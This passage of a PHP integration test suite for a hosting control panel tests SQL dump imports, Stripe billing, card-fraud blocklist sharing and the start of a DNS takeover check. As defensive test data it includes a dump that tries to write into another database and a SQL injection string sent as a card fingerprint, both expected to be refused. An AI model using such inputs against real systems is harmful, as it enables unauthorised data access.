        $dump = "-- MySQL dump\nSET NAMES utf8mb4;\nSET @MYSQLDUMP_TEMP_LOG_BIN = @@SESSION.SQL_LOG_BIN;\nSET @@SESSION.SQL_LOG_BIN= 0;\n"
            . "SET @@GLOBAL.GTID_PURGED=/*!80000 '+'*/ '3e11fa47-71ca-11e1-9e33-c80aa9429562:1-5';\n"
            . "CREATE DATABASE /*!32312 IF NOT EXISTS*/ `u_somewhere_else` /*!40100 DEFAULT CHARACTER SET utf8mb4 */;\nUSE `u_somewhere_else`;\n"
            . "DROP TABLE IF EXISTS `posts`;\nCREATE TABLE `posts` (`id` int NOT NULL, `title` varchar(100), `body` text, PRIMARY KEY (`id`)) ENGINE=InnoDB;\n"
            . "LOCK TABLES `posts` WRITE;\n" . $inserts;
        $dump .= "UNLOCK TABLES;\nCREATE TABLE `audit` (`n` int);\n"
            . "/*!50001 CREATE ALGORITHM=UNDEFINED */\n/*!50013 DEFINER=`root`@`localhost` SQL SECURITY DEFINER */\n/*!50001 VIEW `recent` AS select `posts`.`id` AS `id` from `posts` where (`posts`.`id` > 299990) */;\n"
            . "DELIMITER ;;\n/*!50003 CREATE*/ /*!50017 DEFINER=`root`@`localhost`*/ /*!50003 TRIGGER `posts_ai` AFTER INSERT ON `posts` FOR EACH ROW INSERT INTO audit VALUES (NEW.id) */;;\n"
            . "CREATE DEFINER=`root`@`%` PROCEDURE `post_count`()\nBEGIN\n  SELECT COUNT(*) FROM posts;\nEND ;;\nDELIMITER ;\n"
            . "SET @@SESSION.SQL_LOG_BIN = @MYSQLDUMP_TEMP_LOG_BIN;\n";
        $gz = gzencode($dump, 6);
        assert_true(strlen($dump) > 3 * \ManageHost\Services\ImportService::CHUNK, 'the plain file needs several pieces');
        $trustBefore = (int) Itest::$root->query('SELECT @@GLOBAL.log_bin_trust_function_creators')->fetchColumn();

        [$import, $job, $pieces] = $upload($dump, 'shop-2026-11-29.sql');
        assert_same('done', $job['status'], (string) $job['log']);
        assert_true($pieces >= 4, "uploaded in {$pieces} pieces");
        assert_same(['done', strlen($dump)], [$import['status'], (int) $import['processed_bytes']]);
        assert_true((int) $import['statements'] > 5);
        $count = fn (string $sql) => (int) Itest::$root->query($sql)->fetchColumn();
        assert_same(300000, $count("SELECT COUNT(*) FROM `{$name}`.posts"), 'all rows imported into the chosen database');
        assert_same(0, $count("SELECT COUNT(*) FROM information_schema.SCHEMATA WHERE SCHEMA_NAME = 'u_somewhere_else'"), 'the dump\'s CREATE DATABASE / USE were ignored');
        assert_same("{$dbUser}@localhost", (string) Itest::$root->query("SELECT DEFINER FROM information_schema.VIEWS WHERE TABLE_SCHEMA = '{$name}' AND TABLE_NAME = 'recent'")->fetchColumn(), 'the view belongs to the database user');
        assert_same("{$dbUser}@localhost", (string) Itest::$root->query("SELECT DEFINER FROM information_schema.TRIGGERS WHERE TRIGGER_SCHEMA = '{$name}'")->fetchColumn());
        assert_same("{$dbUser}@localhost", (string) Itest::$root->query("SELECT DEFINER FROM information_schema.ROUTINES WHERE ROUTINE_SCHEMA = '{$name}' AND ROUTINE_NAME = 'post_count'")->fetchColumn());
        assert_same(10, $count("SELECT COUNT(*) FROM `{$name}`.recent"), 'the rehomed view works');
        assert_same(0, $count("SELECT COUNT(*) FROM mysql.user WHERE user LIKE 'mh_imp_%'"), 'the temporary user is gone');
        assert_same($trustBefore, $count('SELECT @@GLOBAL.log_bin_trust_function_creators'), 'global setting restored');

        // Gzip, emptying the database first.
        [$import, $job] = $upload(gzencode("CREATE TABLE `fresh` (`id` int);\nINSERT INTO `fresh` VALUES (1),(2);\n"), 'small.sql.gz', true);
        assert_same('done', $job['status'], (string) $job['log']);
        assert_same(0, $count("SELECT COUNT(*) FROM information_schema.TABLES WHERE TABLE_SCHEMA = '{$name}' AND TABLE_NAME = 'posts'"), 'emptied first');
        assert_same(0, $count("SELECT COUNT(*) FROM information_schema.ROUTINES WHERE ROUTINE_SCHEMA = '{$name}'"));
        assert_same(2, $count("SELECT COUNT(*) FROM `{$name}`.fresh"));

        // A dump that reaches for another database, or has an error, stops and says where.
        [$import, $job] = $upload("INSERT INTO `fresh` VALUES (3);\nCREATE TABLE `managehost_itest`.`stolen` (id int);\n", 'sneaky.sql');
        assert_same('failed', $job['status']);
        assert_true(str_contains((string) $import['error'], 'denied') && str_contains((string) $import['error'], 'line 2'), (string) $import['error']);
        assert_same(0, $count("SELECT COUNT(*) FROM information_schema.TABLES WHERE TABLE_NAME = 'stolen'"), 'least privilege: nothing outside the database');
        [$import] = $upload("INSERT INTO `fresh` VALUES (4);\nINSERT INTO fresh VALUES (5;\n", 'broken.sql');
        assert_true(str_contains((string) $import['error'], 'ERROR 1064') && str_contains((string) $import['error'], 'at line 2'), (string) $import['error']);
        [$import] = $upload(substr(gzencode(str_repeat("INSERT INTO fresh VALUES (9);\n", 50000)), 0, 3000), 'cut.sql.gz');
        assert_same('failed', $import['status']);
        assert_true(str_contains((string) $import['error'], 'ends early'), (string) $import['error']);

        // Upload rules: resumable from the server's offset, sizes enforced, one at a time, cancellable.
        $start = $imports->start($database, 'next.sql', 10, false, null);
        $row = fn () => $db->first('SELECT * FROM db_imports WHERE id = ?', [$start['id']]);
        $piece = function (string $s) { $b = fopen('php://memory', 'w+b'); fwrite($b, $s); rewind($b); return $b; };
        assert_same(5, $imports->chunk($row(), 0, $piece('hello')));
        assert_same(5, $imports->chunk($row(), 0, $piece('hello')), 'a resent piece changes nothing');
        assert_same(5, $imports->chunk($row(), 9, $piece('x')), 'a piece ahead of the server is refused; the client resumes at 5');
        assert_throws(\ManageHost\Core\HttpException::class, fn () => $imports->chunk($row(), 5, $piece('worldTOOLONG')), 'beyond the declared size');
        assert_throws(\ManageHost\Core\HttpException::class, fn () => $imports->complete($row(), null), 'incomplete');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $imports->start($database, 'again.sql', 10, false, null), 'one at a time');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $imports->start($database, 'notes.txt', 10, false, null));
        $imports->cancel($row());
        assert_same('cancelled', $row()['status']);
        assert_true(!is_file(\ManageHost\Services\ImportService::path((int) $start['id'])));

        // A node fetching the file: its token, from its own address only.
        $db->insert('db_imports', ['database_id' => $dbId, 'server_id' => 2, 'filename' => 'x.sql', 'size_bytes' => 1, 'status' => 'queued', 'token_hash' => hash('sha256', str_repeat('ab', 24)), 'created_at' => gmdate('Y-m-d H:i:s'), 'updated_at' => gmdate('Y-m-d H:i:s')]);
        $nid = (int) $db->scalar('SELECT MAX(id) FROM db_imports');
        $ip = (string) $db->scalar('SELECT public_ipv4 FROM servers WHERE id = 2');
        $status = fn (callable $f) => (function () use ($f) { try { $f(); return 200; } catch (\ManageHost\Core\HttpException $e) { return $e->status; } })();
        assert_same(404, $status(fn () => $imports->authorizeDownload($nid, str_repeat('cd', 24), $ip)));
        assert_same(403, $status(fn () => $imports->authorizeDownload($nid, str_repeat('ab', 24), '203.0.113.50')));
        assert_same(200, $status(fn () => $imports->authorizeDownload($nid, str_repeat('ab', 24), $ip)));
        $db->update('db_imports', ['status' => 'done'], 'id = ?', [$nid]);
        assert_same(410, $status(fn () => $imports->authorizeDownload($nid, str_repeat('ab', 24), $ip)));
    } finally {
        Config::set($control);
    }
});

test('integration: billing through Stripe: catalogue, checkout, add-ons prorated, burst usage, failed payments and minimum terms', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, ['billing' => ['enabled' => true, 'stripe' => ['secret_key' => 'rk_test_fake', 'webhook_secret' => 'whsec_test']]]));
    $fake = new FakeStripe();
    $billing = new \ManageHost\Billing\Billing($db, $fake->client());
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $bobId = (int) $site['user_id'];
    $bob = fn () => $db->first('SELECT * FROM users WHERE id = ?', [$bobId]);
    $siteRow = fn () => $db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]);
    $saved = $db->first('SELECT autoscale_enabled, autoscale_warm, backup_frequency, backup_retention FROM sites WHERE id = ?', [$site['id']]);
    $db->query("UPDATE sites SET autoscale_enabled = 0, autoscale_warm = 0, backup_frequency = 'daily', backup_retention = 'standard' WHERE user_id = ?", [$bobId]);
    try {
        // 1. The catalogue: every price, the meter, VAT and the portal; a second run changes nothing.
        $log = $billing->syncCatalogue();
        assert_same(count(\ManageHost\Billing\Catalogue::fixedPrices()), count(array_filter($fake->prices, fn ($p) => $p['recurring']['usage_type'] === 'licensed')), implode("\n", $log));
        $burst = array_values(array_filter($fake->prices, fn ($p) => $p['lookup_key'] === 'mh_burst_critical'))[0];
        assert_same(['12000', '0'], [$burst['tiers'][0]['up_to'], $burst['tiers'][0]['unit_amount']], '200 free hours on Critical');
        assert_same('0.25', $burst['tiers'][1]['unit_amount_decimal']);
        // Calls and large meetings: a meter each, priced from the first minute.
        $rate = fn (string $key) => array_values(array_filter($fake->prices, fn ($p) => $p['lookup_key'] === $key))[0];
        assert_same(['1', 'metered'], [$rate('mh_calls')['unit_amount_decimal'], $rate('mh_calls')['recurring']['usage_type']], '1p a call minute');
        assert_same('0.2', $rate('mh_meetings')['unit_amount_decimal'], '12p a person-hour');
        assert_same(['managehost_burst_minutes', 'managehost_call_minutes', 'managehost_meeting_minutes'], array_values(array_map(fn ($m) => $m['event_name'], $fake->meters)));
        assert_same(1, count($fake->taxRates));
        assert_same(20.0, array_values($fake->taxRates)[0]['percentage']);
        assert_same('false', array_values($fake->portalConfigs)[0]['features']['subscription_cancel']['enabled'], 'cancellations go through us');
        $before = count($fake->prices);
        assert_same(['the catalogue is up to date'], $billing->syncCatalogue());
        assert_same($before, count($fake->prices));

        // 2. A plan and a Stripe customer; Checkout carries the plan, the burst price and VAT.
        $billing->setPlan($bob(), 'production');
        assert_same('production', $bob()['billing_plan']);
        assert_true(str_starts_with((string) $bob()['stripe_customer_id'], 'cus_'));
        $url = $billing->checkoutUrl($bob());
        $session = end($fake->sessions);
        assert_same("https://checkout.stripe.test/{$session['id']}", $url);
        assert_same(['bacs_debit', 'card'], $session['payment_method_types']);
        $lines = array_map(fn ($li) => [$fake->prices[$li['price']]['lookup_key'], $li['quantity'] ?? null], $session['line_items']);
        assert_same([['mh_plan_production', '1'], ['mh_burst_production', null]], $lines, 'metered burst has no quantity');
        assert_true(!empty($session['line_items'][0]['tax_rates'][0]), 'VAT on every line');

        // 3. The customer completes Checkout; the webhook records the subscription. A repeat is ignored.
        $sub = $fake->completeCheckout($session['id']);
        $event = FakeStripe::event('checkout.session.completed', ['id' => $session['id'], 'mode' => 'subscription', 'customer' => $session['customer'], 'subscription' => $sub['id'], 'client_reference_id' => (string) $bobId]);
        assert_true($billing->handleEvent($event));
        assert_true(!$billing->handleEvent($event), 'the same event twice is applied once');
        assert_same([$sub['id'], 'active'], [$bob()['stripe_subscription_id'], $bob()['billing_status']]);
        assert_true($bob()['billing_period_end'] !== null && $bob()['billing_term_ends_at'] === null, 'Production has no minimum term');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $billing->checkoutUrl($bob()), 'only one subscription');

        // 4. Self-service add-ons: switched on, synced to Stripe, with VAT set on the subscription.
        assert_same(null, $billing->setSiteAddon($bob(), $siteRow(), 'frequent_backups', true));
        assert_same('frequent', $siteRow()['backup_frequency']);
        assert_same(['mh_addon_frequent_backups' => 1, 'mh_burst_production' => null, 'mh_plan_production' => 1], $fake->items($sub['id']));
        assert_true(!empty($fake->subscriptions[$sub['id']]['default_tax_rates']), 'VAT on the subscription');
        $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $billing->setSiteAddon($bob(), $siteRow(), 'warm_standby', true));
        assert_true(str_contains($e->getMessage(), 'autoscaling'), $e->getMessage());
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $billing->setSiteAddon($bob(), $siteRow(), 'autoscaling', true), 'autoscaling is set up by an admin');

        // An admin turns autoscaling on: billed through afterChange.
        $db->update('sites', ['autoscale_enabled' => 1], 'id = ?', [$site['id']]);
        assert_same(null, $billing->afterChange($bobId));
        assert_same(1, $fake->items($sub['id'])['mh_addon_autoscaling']);

        // 5. The price preview: half the period left in the fake, so half of £49.
        $p = $billing->preview($bob(), $siteRow(), 'warm_standby', true);
        assert_same(4900, $p['after'] - $p['before']);
        assert_same(2450, $p['proration']);
        assert_same(null, $billing->setSiteAddon($bob(), $siteRow(), 'warm_standby', true));
        assert_same(1, (int) $siteRow()['autoscale_warm']);
        assert_same(1, $fake->items($sub['id'])['mh_addon_warm_standby']);

        // 6. A price review: a new price takes the lookup key; the next sync moves the item to it.
        Config::set(Config::merge(Config::all(), ['billing' => ['prices' => ['warm_standby' => 5900]]]));
        assert_true(in_array('repriced mh_addon_warm_standby at £59.00/month', $billing->syncCatalogue(), true));
        assert_true($billing->sync($bob()));
        $warm = array_values(array_filter($fake->subscriptions[$sub['id']]['items']['data'], fn ($i) => ($i['price']['metadata']['managehost'] ?? '') === 'mh_addon_warm_standby'));
        assert_same(1, count($warm), 'moved to the new price, not added twice');
        assert_same(5900, $warm[0]['price']['unit_amount']);
        assert_true(!$billing->sync($bob()), 'nothing more to change');

        // 7. Burst minutes: one per autoscaled server per minute, counted once per minute, sent once a day.
        $placement = $db->first('SELECT * FROM site_placements WHERE site_id = ? ORDER BY id LIMIT 1', [$site['id']]);
        $db->update('site_placements', ['autoscaled' => 1, 'in_rotation' => 1, 'rotation_hold' => null, 'status' => 'active'], 'id = ?', [$placement['id']]);
        $db->query("DELETE FROM billing_catalogue WHERE name = 'state:usage_minute'");
        $day = gmdate('Y-m-d', time() - 2 * 86400);
        $t = (int) strtotime("{$day} 10:00:30 UTC");
        assert_true($billing->recordUsage($t) >= 1);
        assert_same(0, $billing->recordUsage($t + 20), 'same minute: not counted again');
        assert_true($billing->recordUsage($t + 60) >= 1);
        $db->update('site_placements', ['autoscaled' => (int) $placement['autoscaled'], 'in_rotation' => (int) $placement['in_rotation'], 'rotation_hold' => $placement['rotation_hold'], 'status' => $placement['status']], 'id = ?', [$placement['id']]);
        assert_same(2, (int) $db->scalar('SELECT minutes FROM billing_usage WHERE site_id = ? AND day = ?', [$site['id'], $day]));
        assert_same(['sent' => 0, 'skipped' => 0, 'failed' => 0], $billing->reportUsage($t), 'today is not finished');
        $r = $billing->reportUsage($t + 86400);
        assert_same(1, $r['sent'], json_encode($r));
        $ev = end($fake->meterEvents);
        assert_same(['managehost_burst_minutes', '2', (string) $bob()['stripe_customer_id'], "mh-burst-{$site['id']}-{$day}"], [$ev['event_name'], $ev['payload']['value'], $ev['payload']['stripe_customer_id'], $ev['identifier']]);
        assert_same(['sent' => 0, 'skipped' => 0, 'failed' => 0], $billing->reportUsage($t + 86400), 'sent once');

        // 8. A failed payment: the panel shows it, admins are alerted at 7 days, optional add-ons pause at 14.
        $now = time();
        $billing->handleEvent(FakeStripe::event('invoice.payment_failed', ['id' => 'in_1', 'customer' => $bob()['stripe_customer_id'], 'amount_due' => 99000, 'number' => 'MH-0001']));
        assert_true($bob()['billing_past_due_since'] !== null);
        $keys = fn (int $at) => array_column((new \ManageHost\Alerts\Alerts($db))->conditions($at), 'key');
        assert_true(!in_array("billing.overdue:{$bobId}", $keys($now + 3 * 86400), true), 'no alert in the first days');
        assert_true(in_array("billing.overdue:{$bobId}", $keys($now + 8 * 86400), true), 'admins alerted after 7 days');
        assert_same([], $billing->enforceGrace($now + 10 * 86400));
        assert_same([$bobId], $billing->enforceGrace($now + 15 * 86400));
        assert_same(['daily', 0, 'warm_standby,frequent_backups'], [$siteRow()['backup_frequency'], (int) $siteRow()['autoscale_warm'], $siteRow()['billing_paused']]);
        assert_same(1, (int) $siteRow()['autoscale_enabled'], 'autoscaling is never paused');
        assert_true(!isset($fake->items($sub['id'])['mh_addon_frequent_backups']), 'paused add-ons are credited');
        $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $billing->setSiteAddon($bob(), $siteRow(), 'frequent_backups', true));
        assert_true(str_contains($e->getMessage(), 'paused'), $e->getMessage());

        // The timeline: a reminder at 7 days, sites suspended at 14 (not ones an admin suspended by hand).
        $closure = new \ManageHost\Billing\Closure($db, Itest::$queue);
        assert_same([], $closure->run($now + 3 * 86400));
        assert_same(["customer #{$bobId}: reminder sent"], $closure->run($now + 8 * 86400));
        assert_same([], $closure->run($now + 9 * 86400), 'once');
        $active = (int) $db->scalar("SELECT COUNT(*) FROM sites WHERE user_id = ? AND status = 'active'", [$bobId]);
        assert_true($active >= 1);
        assert_same(["customer #{$bobId}: {$active} site(s) suspended (unpaid)"], $closure->run($now + 15 * 86400));
        Itest::work();
        assert_same(['suspended', 1], [$siteRow()['status'], (int) $siteRow()['billing_suspended']]);
        assert_true($bob()['billing_suspended_at'] !== null);

        // Paid: everything comes back on its own.
        $billing->handleEvent(FakeStripe::event('invoice.paid', ['id' => 'in_1', 'customer' => $bob()['stripe_customer_id']]));
        Itest::work();
        assert_same(['active', 0], [$siteRow()['status'], (int) $siteRow()['billing_suspended']]);
        assert_same([null, null], [$bob()['billing_suspended_at'], $bob()['billing_notices']]);
        assert_same([null, null], [$bob()['billing_past_due_since'], $bob()['billing_paused_at']]);
        assert_same(['frequent', 1, null], [$siteRow()['backup_frequency'], (int) $siteRow()['autoscale_warm'], $siteRow()['billing_paused']]);
        assert_same(1, $fake->items($sub['id'])['mh_addon_frequent_backups']);

        // 9. Critical: a 12-month minimum term; cancelling early needs an admin override.
        $billing->setPlan($bob(), 'critical');
        assert_same(gmdate('Y-m-d', strtotime('+12 months')), $bob()['billing_term_ends_at']);
        $items = $fake->items($sub['id']);
        assert_true(isset($items['mh_plan_critical']) && !isset($items['mh_plan_production']) && !isset($items['mh_addon_autoscaling']) && !isset($items['mh_addon_warm_standby']), json_encode($items));
        assert_true(array_key_exists('mh_burst_critical', $items) && !array_key_exists('mh_burst_production', $items), 'burst price follows the plan');
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $billing->cancel($bob()));
        $billing->cancel($bob(), true);
        assert_true($bob()['billing_cancel_at'] !== null);

        // 10. Subscription deleted at Stripe: recorded, and nothing more is reported or synced.
        $billing->handleEvent(FakeStripe::event('customer.subscription.deleted', $fake->subscriptions[$sub['id']]));
        assert_same('canceled', $bob()['billing_status']);
        assert_same(null, $billing->afterChange($bobId));
    } finally {
        Config::set($control);
        $db->update('sites', $saved, 'id = ?', [$site['id']]);
        $db->query("UPDATE sites SET billing_paused = NULL WHERE user_id = ?", [$bobId]);
        $db->query("UPDATE users SET billing_plan = NULL, stripe_customer_id = NULL, stripe_subscription_id = NULL, billing_status = NULL, billing_period_end = NULL, billing_term_ends_at = NULL, billing_cancel_at = NULL, billing_past_due_since = NULL, billing_paused_at = NULL WHERE id = ?", [$bobId]);
    }
});

test('integration: card fraud on hosting payments, left alone on GhostParse\'s, and blocked cards shared both ways', function () {
    $db = Itest::$db;
    $control = Config::all();
    $secret = str_repeat('k', 64);
    Config::set(Config::merge($control, ['billing' => ['enabled' => true, 'stripe' => ['secret_key' => 'rk_test_fake', 'webhook_secret' => 'whsec_test'],
        'blocklist' => ['secret' => $secret, 'peer_url' => 'https://ghostparse.test/v1/billing/blocked-cards']]]));
    $fake = new FakeStripe();
    $sent = [];
    $down = false;
    $cards = new \ManageHost\Billing\CardBlocklist($db, $secret, 'https://ghostparse.test/v1/billing/blocked-cards', function (string $url, array $headers, string $body) use (&$sent, &$down): int {
        if ($down) {
            throw new \RuntimeException("GhostParse didn't answer: connection refused");
        }
        $sig = '';
        foreach ($headers as $h) {
            if (str_starts_with($h, 'X-Blocklist-Signature: ')) {
                $sig = substr($h, 23);
            }
        }
        $sent[] = ['url' => $url, 'body' => $body, 'sig' => $sig];
        return 200;
    });
    $billing = new \ManageHost\Billing\Billing($db, $fake->client(), $cards);
    $bobId = $db->insert('users', ['name' => 'Fraud Test', 'company' => 'Fraud Test Ltd', 'email' => 'fraud-test@example.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $bob = fn () => $db->first('SELECT * FROM users WHERE id = ?', [$bobId]);
    $fake->customers['cus_bob'] = ['id' => 'cus_bob', 'metadata' => ['managehost_user_id' => (string) $bobId]];
    $db->update('users', ['stripe_customer_id' => 'cus_bob'], 'id = ?', [$bobId]);
    $events = fn () => $db->all('SELECT * FROM billing_fraud_events ORDER BY id');
    try {
        // 1. GhostParse's customer on the shared Stripe account: none of ours to touch.
        $fake->customers['cus_gp'] = ['id' => 'cus_gp', 'metadata' => ['account_id' => 'acct_gp1']];
        $gp = $fake->charge('cus_gp', 'fp_gp_stolen');
        $billing->handleEvent(FakeStripe::event('radar.early_fraud_warning.created', ['id' => 'issfr_gp', 'charge' => $gp['id'], 'actionable' => true, 'fraud_type' => 'unauthorized_use_of_card']));
        $billing->handleEvent(FakeStripe::event('charge.dispute.created', ['id' => 'dp_gp', 'charge' => $gp['id'], 'reason' => 'fraudulent', 'amount' => 900]));
        $billing->handleEvent(FakeStripe::event('review.opened', ['id' => 'prv_gp', 'charge' => $gp['id'], 'reason' => 'rule']));
        assert_same([], $fake->refunds, 'no refund of a GhostParse payment');
        assert_same([], $events());
        assert_true(!$cards->isBlocked('fp_gp_stolen'));

        // 2. A fraud warning on Bob's payment: refunded once, card blocked (shared, signed), removed, admins told. Sites untouched.
        $ch = $fake->charge('cus_bob', 'fp_stolen');
        $efw = FakeStripe::event('radar.early_fraud_warning.created', ['id' => 'issfr_1', 'charge' => $ch['id'], 'actionable' => true, 'fraud_type' => 'unauthorized_use_of_card'], 'evt_efw1');
        assert_true($billing->handleEvent($efw));
        assert_true(!$billing->handleEvent($efw), 'once');
        assert_same([['charge' => $ch['id'], 'reason' => 'fraudulent']], $fake->refunds);
        $refundReq = array_values(array_filter($fake->requests, fn ($r) => $r['path'] === '/v1/refunds'))[0];
        assert_true(in_array('Idempotency-Key: mh-efw-refund-issfr_1', $refundReq['headers'], true), json_encode($refundReq['headers']));
        assert_same([$ch['payment_method']], $fake->detached);
        $row = $db->first("SELECT * FROM blocked_cards WHERE fingerprint = 'fp_stolen'");
        assert_same(['local', $bobId], [$row['source'], (int) $row['user_id']]);
        assert_same(1, count($sent));
        $msg = json_decode($sent[0]['body'], true);
        assert_same(['block', 'fp_stolen', 'managehost'], [$msg['action'], $msg['fingerprint'], $msg['source']]);
        assert_true(!str_contains($sent[0]['body'], 'cus_bob') && !str_contains($sent[0]['body'], (string) $bob()['email']), 'no customer details leave');
        assert_true(\ManageHost\Billing\CardBlocklist::verify($sent[0]['body'], $sent[0]['sig'], $secret));
        $e = $events()[0];
        assert_same(['fraud_warning', 'critical', $bobId, 'visa ending 4242, issued in GB'], [$e['kind'], $e['severity'], (int) $e['user_id'], $e['card']]);
        assert_true(str_contains($e['message'], 'refunded') && str_contains($e['message'], 'here and on GhostParse') && str_contains($e['message'], 'sites keep running'), $e['message']);
        $alert = array_values(array_filter((new \ManageHost\Alerts\Alerts($db))->events(time()), fn ($a) => str_starts_with($a['key'], 'billing.fraud:')));
        assert_same(1, count($alert));
        assert_same(['critical', "/customers/{$bobId}#billing"], [$alert[0]['severity'], $alert[0]['url']]);
        assert_true(str_starts_with($alert[0]['subject'], 'Card fraud: '), $alert[0]['subject']);

        // 3. Chargebacks: a fraud one blocks without a refund; others only tell the admins. A review tells them too.
        $ch2 = $fake->charge('cus_bob', 'fp_disputed');
        $billing->handleEvent(FakeStripe::event('charge.dispute.created', ['id' => 'dp_1', 'charge' => $ch2['id'], 'reason' => 'product_unacceptable', 'amount' => 59500]));
        assert_true(!$cards->isBlocked('fp_disputed'));
        $billing->handleEvent(FakeStripe::event('charge.dispute.created', ['id' => 'dp_2', 'charge' => $ch2['id'], 'reason' => 'fraudulent', 'amount' => 59500]));
        assert_true($cards->isBlocked('fp_disputed'));
        $billing->handleEvent(FakeStripe::event('review.opened', ['id' => 'prv_1', 'charge' => $ch2['id'], 'reason' => 'rule']));
        assert_same(1, count($fake->refunds), 'a disputed payment is not refunded');
        assert_same(['fraud_warning:critical', 'dispute:warning', 'dispute:critical', 'review:warning'], array_map(fn ($r) => "{$r['kind']}:{$r['severity']}", $events()));

        // 4. A former customer (tagged ours, no panel account any more) is still ours.
        $fake->customers['cus_gone'] = ['id' => 'cus_gone', 'metadata' => ['managehost_user_id' => '999999']];
        $ch3 = $fake->charge('cus_gone', 'fp_gone');
        $billing->handleEvent(FakeStripe::event('radar.early_fraud_warning.created', ['id' => 'issfr_3', 'charge' => $ch3['id'], 'actionable' => true]));
        assert_same(2, count($fake->refunds));
        assert_true($cards->isBlocked('fp_gone'));

        // 5. GhostParse's blocks arrive signed. Replays, forgeries and junk are refused; an unblock only lifts its own blocks.
        assert_same(['fp_stolen', 'fp_disputed', 'fp_gone'], array_map(fn ($s) => json_decode($s['body'], true)['fingerprint'], $sent), 'each block made here is shared');
        $fromGp = function (array $change, ?string $sig = null) use ($cards, $secret): array {
            $body = json_encode($change);
            return $cards->receive($body, $sig ?? \ManageHost\Billing\CardBlocklist::sign($body, $secret));
        };
        assert_same([200, ['applied' => true]], $fromGp(['action' => 'block', 'fingerprint' => 'fp_gp_bad', 'reason' => 'Stripe Radar early fraud warning']));
        assert_same([200, ['applied' => false]], $fromGp(['action' => 'block', 'fingerprint' => 'fp_gp_bad']));
        assert_same(401, $fromGp(['action' => 'block', 'fingerprint' => 'fp_forged'], 'v1=00')[0]);
        assert_same(401, $fromGp(['action' => 'block', 'fingerprint' => 'fp_forged'], \ManageHost\Billing\CardBlocklist::sign(json_encode(['action' => 'block', 'fingerprint' => 'fp_forged']), $secret, time() - 600))[0]);
        assert_same(400, $fromGp(['action' => 'drop', 'fingerprint' => 'fp_forged'])[0]);
        assert_same(400, $fromGp(['action' => 'block', 'fingerprint' => "x' OR 1=1 --"])[0]);
        assert_true(!$cards->isBlocked('fp_forged'));
        assert_same([200, ['applied' => false]], $fromGp(['action' => 'unblock', 'fingerprint' => 'fp_stolen']), 'our own block stays');
        assert_true($cards->isBlocked('fp_stolen'));
        assert_same(3, count($sent), 'GhostParse\'s blocks are not sent back');
        assert_true(!$cards->unblock('fp_gp_bad'), 'and ours can\'t lift theirs');
        assert_same(404, (new \ManageHost\Billing\CardBlocklist($db))->receive('{}', '')[0], 'not set up: not there');

        // 6. That card on Bob: added through the portal, removed; paying a new subscription with it, refunded and removed.
        $billing->handleEvent(FakeStripe::event('payment_method.attached', ['id' => 'pm_gp_bad', 'customer' => 'cus_bob', 'card' => ['brand' => 'visa', 'last4' => '0005', 'fingerprint' => 'fp_gp_bad']]));
        assert_true(in_array('pm_gp_bad', $fake->detached, true));
        $billing->handleEvent(FakeStripe::event('payment_method.attached', ['id' => 'pm_fine', 'customer' => 'cus_bob', 'card' => ['brand' => 'visa', 'last4' => '1111', 'fingerprint' => 'fp_fine']]));
        assert_true(!in_array('pm_fine', $fake->detached, true), 'a good card stays');
        $paid = $fake->charge('cus_bob', 'fp_gp_bad');
        $fake->subscriptions['sub_900'] = ['id' => 'sub_900', 'object' => 'subscription', 'customer' => 'cus_bob', 'status' => 'active', 'start_date' => time(), 'cancel_at' => null, 'default_tax_rates' => [], 'items' => ['data' => []]];
        $billing->handleEvent(FakeStripe::event('checkout.session.completed', ['id' => 'cs_x', 'mode' => 'subscription', 'customer' => 'cus_bob', 'subscription' => 'sub_900', 'client_reference_id' => (string) $bobId]));
        assert_same($paid['id'], end($fake->refunds)['charge']);
        assert_true(in_array($paid['payment_method'], $fake->detached, true));
        assert_same('sub_900', $bob()['stripe_subscription_id'], 'the subscription is left for an admin to decide');
        assert_same(['blocked_card', 'blocked_card'], array_slice(array_column($events(), 'kind'), -2));

        // 7. GhostParse down: changes wait, in order, and go when it's back.
        $down = true;
        $cards->block('fp_a', 'stolen');
        $cards->unblock('fp_a');
        assert_same(2, (int) $db->scalar('SELECT COUNT(*) FROM card_blocklist_outbox WHERE sent_at IS NULL'));
        assert_true(str_contains((string) $db->scalar('SELECT last_error FROM card_blocklist_outbox WHERE sent_at IS NULL ORDER BY id LIMIT 1'), 'connection refused'));
        $down = false;
        $before = count($sent);
        assert_same(2, $cards->sync());
        assert_same(['block fp_a', 'unblock fp_a'], array_map(fn ($s) => json_decode($s['body'], true)['action'] . ' ' . json_decode($s['body'], true)['fingerprint'], array_slice($sent, $before)));
        assert_same(0, $cards->sync());

        // 8. The customer page shows what happened.
        $html = \ManageHost\Core\View::capture('customers/billing-card', ['customer' => $bob(), 'billing' => ['enabled' => true, 'quantities' => [], 'monthly' => 0, 'extras' => [], 'minutes' => 0, 'events' => [],
            'fraud' => $db->all('SELECT * FROM billing_fraud_events WHERE user_id = ? ORDER BY id DESC LIMIT 5', [$bobId])]]);
        assert_true(str_contains($html, 'Card fraud') && str_contains($html, 'https://dashboard.stripe.com/payments/' . $paid['id']), 'fraud on the billing card');
    } finally {
        Config::set($control);
        $db->query('DELETE FROM billing_events WHERE user_id = ?', [$bobId]);
        $db->query('DELETE FROM users WHERE id = ?', [$bobId]);
        $db->query('DELETE FROM blocked_cards');
        $db->query('DELETE FROM card_blocklist_outbox');
        $db->query('DELETE FROM billing_fraud_events');
    }
});

test('integration: a site whose DNS is in use elsewhere is made ready, and only takes over the name when an admin goes live', function () {
    $db = Itest::$db;
    $zoneId = Itest::$cf->addZone('takeover.test');
    Itest::$cf->records[$zoneId] = [
        'old1' => ['id' => 'old1', 'type' => 'CNAME', 'name' => 'takeover.test', 'content' => 'old-host.example.net', 'proxied' => true, 'proxiable' => true],
        'old2' => ['id' => 'old2', 'type' => 'A', 'name' => 'www.takeover.test', 'content' => '203.0.113.9', 'proxied' => false, 'proxiable' => true],
        'mx' => ['id' => 'mx', 'type' => 'MX', 'name' => 'takeover.test', 'content' => 'mail.example.net', 'proxiable' => false],
    ];
